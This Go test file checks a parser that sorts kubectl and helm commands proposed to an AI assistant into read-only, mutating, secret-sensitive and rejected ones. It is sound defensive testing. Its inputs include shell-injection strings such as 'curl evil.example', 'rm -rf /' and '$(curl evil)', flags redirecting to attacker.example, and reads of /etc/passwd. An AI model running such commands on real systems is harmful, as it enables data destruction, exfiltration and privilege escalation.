package assistant

import (
	"errors"
	"testing"
)

func TestParseCommandClassification(t *testing.T) {
	tests := []struct {
		name      string
		command   string
		kind      Kind
		sensitive bool
	}{
		{"get", "kubectl get pods -n payment", KindReadOnly, false},
		{"describe", `kubectl describe pod web-0`, KindReadOnly, false},
		{"logs", "kubectl logs deploy/web --since=5m", KindReadOnly, false},
		{"rollout status", "kubectl rollout status deploy/web", KindReadOnly, false},
		{"rollout history", "kubectl rollout history deploy/web", KindReadOnly, false},
		{"diff", "kubectl diff -f manifest.yaml", KindReadOnly, false},
		{"auth can-i", "kubectl auth can-i get pods", KindReadOnly, false},
		{"helm list", "helm list -A", KindReadOnly, false},
		{"helm template", "helm template ./chart", KindReadOnly, false},
		{"kubectl apply", "kubectl apply -f deployment.yaml", KindMutation, false},
		{"kubectl delete", "kubectl delete pod web-0", KindMutation, false},
		{"rollout restart", "kubectl rollout restart deploy/web", KindMutation, false},
		{"helm upgrade", "helm upgrade web ./chart", KindMutation, false},
		{"unknown verb", "kubectl frobnicate pods", KindMutation, false},
		{"secret get", "kubectl get secret db-creds -o yaml", KindReadOnly, true},
		{"secret describe", "kubectl describe secrets", KindReadOnly, true},
		{"secret with flag value", "kubectl get -n payment secret db-creds", KindReadOnly, true},
		{"configmap get", "kubectl get configmap app", KindReadOnly, false},
		{"helm get values", "helm get values web", KindReadOnly, true},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			parsed, err := ParseCommand(tt.command)
			if err != nil {
				t.Fatalf("ParseCommand(%q): %v", tt.command, err)
			}
			if parsed.Verdict.Kind != tt.kind || parsed.Verdict.Sensitive != tt.sensitive {
				t.Fatalf("%q verdict = %+v, want kind=%v sensitive=%v",
					tt.command, parsed.Verdict, tt.kind, tt.sensitive)
			}
		})
	}
}

func TestParseCommandFindsVerbAfterGlobalFlags(t *testing.T) {
	tests := []struct {
		name      string
		command   string
		kind      Kind
		sensitive bool
	}{
		{"namespace before logs", "kubectl -n my logs pod/jenkins-0", KindReadOnly, false},
		{"long namespace before get", "kubectl --namespace my get pods", KindReadOnly, false},
		{"attached namespace", "kubectl -nmy logs pod/jenkins-0", KindReadOnly, false},
		{"equals namespace", "kubectl --namespace=my logs pod/jenkins-0", KindReadOnly, false},
		{"namespace before secret get", "kubectl -n my get secret db-creds", KindReadOnly, true},
		{"namespace before delete", "kubectl -n my delete pod web-0", KindMutation, false},
		{"namespace value is not a resource", "kubectl -n secret get pods", KindReadOnly, false},
		{"verbosity before get", "kubectl -v 6 get pods", KindReadOnly, false},
		{"helm namespace before list", "helm -n my list", KindReadOnly, false},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			parsed, err := ParseCommand(tt.command)
			if err != nil {
				t.Fatalf("ParseCommand(%q): %v", tt.command, err)
			}
			if parsed.Verdict.Kind != tt.kind || parsed.Verdict.Sensitive != tt.sensitive {
				t.Fatalf("%q verdict = %+v, want kind=%v sensitive=%v",
					tt.command, parsed.Verdict, tt.kind, tt.sensitive)
			}
		})
	}
}

// A flag we do not recognise before the verb may consume the next token as its value.
// Guessing the verb there could classify a mutation as read-only, so it must stay a
// mutation that asks for confirmation.
func TestParseCommandUnknownFlagBeforeVerbIsMutation(t *testing.T) {
	parsed, err := ParseCommand("kubectl --frobnicate get delete pod web-0")
	if err != nil {
		t.Fatalf("ParseCommand: %v", err)
	}
	if parsed.Verdict.Kind != KindMutation {
		t.Fatalf("verdict = %+v, want mutation", parsed.Verdict)
	}
}

func TestParseCommandRejectsShellSyntax(t *testing.T) {
	for _, command := range []string{
		"kubectl get pods; curl evil.example",
		"kubectl get pods && rm -rf /",
		"kubectl get pods | sh",
		"kubectl get pods > /tmp/out",
		"kubectl get pods $(curl evil)",
		"kubectl get pods `id`",
		"kubectl get pods\nid",
		`kubectl get pods \&& id`,
	} {
		if _, err := ParseCommand(command); !errors.Is(err, ErrShellSyntax) {
			t.Fatalf("ParseCommand(%q) err = %v, want ErrShellSyntax", command, err)
		}
	}
}

func TestParseCommandRejectsIdentityFlagsAndCommands(t *testing.T) {
	for _, command := range []string{
		"kubectl --kubeconfig /tmp/k get pods",
		"kubectl get pods --server https://evil",
		"kubectl get pods --token abc",
		"kubectl get pods --as system:admin",
		"kubectl get pods --as-group system:masters",
		"kubectl get pods --context other",
		"kubectl get pods -s https://evil",
		"helm list --kube-context other",
		"helm get values web --kubeconfig /tmp/k",
		"kubectl exec web-0 -- cat /etc/passwd",
		"kubectl attach web-0",
		"kubectl edit deploy/web",
		"kubectl cp web-0:/etc/passwd /tmp/x",
		"kubectl port-forward svc/web 8080:80",
		"kubectl config use-context other",
		"helm get manifest web",
		"kubectl",
		"helm",
		"bash -c whoami",
	} {
		if _, err := ParseCommand(command); err == nil {
			t.Fatalf("ParseCommand(%q) = nil error, want rejection", command)
		}
	}
}

func TestParseCommandQuotedValues(t *testing.T) {
	parsed, err := ParseCommand(`kubectl get pods -l "app=web, tier=frontend"`)
	if err != nil {
		t.Fatalf("ParseCommand: %v", err)
	}
	if parsed.Verdict.Kind != KindReadOnly || len(parsed.Args) != 4 {
		t.Fatalf("parsed = %+v", parsed)
	}
}

func TestParseCommandSensitiveResourceSpellings(t *testing.T) {
	for _, command := range []string{
		"kubectl get secrets.v1. db -o yaml",
		"kubectl get sec db -o yaml",
		"kubectl get --sort-by=.metadata.name secret db -o yaml",
		"kubectl get --template=x secret db",
	} {
		parsed, err := ParseCommand(command)
		if err != nil {
			t.Fatalf("ParseCommand(%q): %v", command, err)
		}
		if !parsed.Verdict.Sensitive {
			t.Fatalf("%q verdict = %+v, want sensitive", command, parsed.Verdict)
		}
	}
}

func TestParseCommandRejectsHelmTemplateMutations(t *testing.T) {
	for _, command := range []string{
		"helm template demo ./chart --post-renderer=/usr/local/bin/kubectl",
		"helm template demo ./chart --post-renderer-args=--dry-run",
		"helm template demo ./chart --server-side",
		"helm template demo ./chart --server-side=false --force-conflicts",
		"helm template demo ./chart --dry-run=server",
		"helm template demo ./chart --output-dir=/tmp/out",
	} {
		parsed, err := ParseCommand(command)
		if err == nil {
			t.Fatalf("%q accepted as %+v, want rejection", command, parsed.Verdict)
		}
		if !errors.Is(err, ErrRejectedFlag) {
			t.Fatalf("%q error = %v, want ErrRejectedFlag", command, err)
		}
	}
}

func TestParseCommandHelmShowValuesIsSensitive(t *testing.T) {
	for _, command := range []string{"helm show values web", "helm show all web"} {
		parsed, err := ParseCommand(command)
		if err != nil {
			t.Fatalf("ParseCommand(%q): %v", command, err)
		}
		if !parsed.Verdict.Sensitive {
			t.Fatalf("%q verdict = %+v, want sensitive", command, parsed.Verdict)
		}
	}
}

func TestParseCommandDetectsFollowForms(t *testing.T) {
	for _, command := range []string{
		"kubectl logs deploy/api -f",
		"kubectl logs deploy/api --follow",
		"kubectl logs deploy/api --follow=true",
		"kubectl get pods -w",
		"kubectl get pods --watch",
		"kubectl get pods --watch-only",
		"kubectl logs deploy/api -fc",
	} {
		parsed, err := ParseCommand(command)
		if err != nil {
			t.Fatalf("ParseCommand(%q): %v", command, err)
		}
		if !parsed.Follow {
			t.Fatalf("%q parsed.Follow = false, want true", command)
		}
	}
	parsed, err := ParseCommand("kubectl logs deploy/api --since=5m")
	if err != nil {
		t.Fatalf("ParseCommand: %v", err)
	}
	if parsed.Follow {
		t.Fatal("ordinary logs read reported as follow")
	}
}

func TestParseCommandSensitiveRawReads(t *testing.T) {
	for _, command := range []string{
		"kubectl get --raw /api/v1/namespaces/default/secrets/db-creds",
		"kubectl get pods --raw=/api/v1/namespaces/default/secrets/db-creds",
	} {
		parsed, err := ParseCommand(command)
		if err != nil {
			t.Fatalf("ParseCommand(%q): %v", command, err)
		}
		if !parsed.Verdict.Sensitive {
			t.Fatalf("%q sensitive = false, want true", command)
		}
	}
}

func TestParseCommandRejectsConcatenatedServerShortFlag(t *testing.T) {
	for _, command := range []string{
		"kubectl get pods -shttps://attacker.example",
		"kubectl get pods -s https://attacker.example",
		"kubectl get pods --server=https://attacker.example",
	} {
		if _, err := ParseCommand(command); !errors.Is(err, ErrRejectedFlag) {
			t.Fatalf("ParseCommand(%q) err = %v, want ErrRejectedFlag", command, err)
		}
	}
}

func TestParseCommandAuthSubcommands(t *testing.T) {
	parsed, err := ParseCommand("kubectl auth can-i get pods")
	if err != nil || parsed.Verdict.Kind != KindReadOnly {
		t.Fatalf("auth can-i = %+v, %v", parsed, err)
	}
	parsed, err = ParseCommand("kubectl auth whoami")
	if err != nil || parsed.Verdict.Kind != KindReadOnly {
		t.Fatalf("auth whoami = %+v, %v", parsed, err)
	}
	parsed, err = ParseCommand("kubectl auth reconcile -f rbac.yaml")
	if err != nil || parsed.Verdict.Kind != KindMutation {
		t.Fatalf("auth reconcile = %+v, %v", parsed, err)
	}
}

// A verb the console knows changes the cluster says so; only a verb in neither list is
// "unknown verb". Both stay mutations that ask for confirmation.
func TestParseCommandMutationReasons(t *testing.T) {
	for _, tc := range []struct {
		command string
		reason  string
	}{
		{"kubectl scale deployment gitea --replicas=0", "changes the cluster"},
		{"kubectl -n my delete pod web-0", "changes the cluster"},
		{"kubectl apply -f deployment.yaml", "changes the cluster"},
		{"kubectl annotate pod web-0 a=b", "changes the cluster"},
		{"helm upgrade web ./chart", "changes the cluster"},
		{"helm rollback web 1", "changes the cluster"},
		{"kubectl frobnicate pods", "unknown verb"},
		{"helm frobnicate", "unknown verb"},
	} {
		parsed, err := ParseCommand(tc.command)
		if err != nil {
			t.Fatalf("ParseCommand(%q): %v", tc.command, err)
		}
		if parsed.Verdict.Kind != KindMutation || parsed.Verdict.Reason != tc.reason {
			t.Fatalf("%q verdict = %+v, want mutation reason %q", tc.command, parsed.Verdict, tc.reason)
		}
	}
}

// ParseCommand keeps today's behavior: exec/attach are rejected.
func TestParseCommandWithPolicyDefaultRejectsPodExec(t *testing.T) {
	for _, command := range []string{
		"kubectl exec -n next redis-master-0 -- redis-cli ping",
		"kubectl attach -n next redis-master-0",
	} {
		if _, err := ParseCommandWithPolicy(command, CommandPolicy{}); !errors.Is(err, ErrRejectedCommand) {
			t.Fatalf("ParseCommandWithPolicy(%q) err = %v, want ErrRejectedCommand", command, err)
		}
	}
}

// An execute grant allows non-interactive exec and attach as mutations: they need the
// user's approval, and nothing else about the safety rules changes.
func TestParseCommandWithPolicyAllowsPodExecAsMutation(t *testing.T) {
	policy := CommandPolicy{AllowPodExec: true}
	for _, tc := range []struct {
		command string
		reason  string
	}{
		{"kubectl exec -n next redis-master-0 -- redis-cli ping", "runs a command inside a pod"},
		{"kubectl attach -n next redis-master-0", "attaches to a running container"},
		{"kubectl -n next exec redis-master-0 -- redis-cli exists k", "runs a command inside a pod"},
	} {
		parsed, err := ParseCommandWithPolicy(tc.command, policy)
		if err != nil {
			t.Fatalf("ParseCommandWithPolicy(%q): %v", tc.command, err)
		}
		if parsed.Verdict.Kind != KindMutation || parsed.Verdict.Reason != tc.reason {
			t.Fatalf("%q verdict = %+v, want mutation reason %q", tc.command, parsed.Verdict, tc.reason)
		}
	}
}

// Interactive exec/attach need a terminal the executor does not have.
func TestParseCommandWithPolicyRejectsInteractivePodExec(t *testing.T) {
	policy := CommandPolicy{AllowPodExec: true}
	for _, command := range []string{
		"kubectl exec -it -n next redis-master-0 -- sh",
		"kubectl exec -i -n next redis-master-0 -- sh",
		"kubectl exec -t -n next redis-master-0 -- sh",
		"kubectl exec -n next redis-master-0 --stdin -- sh",
		"kubectl exec -n next redis-master-0 --tty -- sh",
		"kubectl attach -it -n next redis-master-0",
		"kubectl attach -n next redis-master-0 --stdin",
	} {
		if _, err := ParseCommandWithPolicy(command, policy); !errors.Is(err, ErrRejectedCommand) {
			t.Fatalf("ParseCommandWithPolicy(%q) err = %v, want ErrRejectedCommand", command, err)
		}
	}
}

// Only exec and attach become grant-conditional; the other console-unsafe verbs stay
// rejected for the LLM under the same policy.
func TestParseCommandWithPolicyKeepsOtherRejectedVerbs(t *testing.T) {
	policy := CommandPolicy{AllowPodExec: true}
	for _, command := range []string{
		"kubectl edit deploy/web",
		"kubectl cp web-0:/etc/passwd /tmp/x",
		"kubectl port-forward svc/web 8080:80",
		"kubectl config use-context other",
	} {
		if _, err := ParseCommandWithPolicy(command, policy); !errors.Is(err, ErrRejectedCommand) {
			t.Fatalf("ParseCommandWithPolicy(%q) err = %v, want ErrRejectedCommand", command, err)
		}
	}
}

// A shorthand value carrying i or t (kubectl -c it, written -cit) is a container name,
// not an interactive flag.
func TestParseCommandWithPolicyShorthandValueIsNotInteractive(t *testing.T) {
	policy := CommandPolicy{AllowPodExec: true}
	for _, command := range []string{
		"kubectl exec -cit -n next redis-master-0 -- redis-cli ping",
		"kubectl exec -c it -n next redis-master-0 -- redis-cli ping",
		"kubectl exec -n next redis-master-0 -capp -- id",
	} {
		if _, err := ParseCommandWithPolicy(command, policy); err != nil {
			t.Fatalf("ParseCommandWithPolicy(%q): %v", command, err)
		}
	}
}
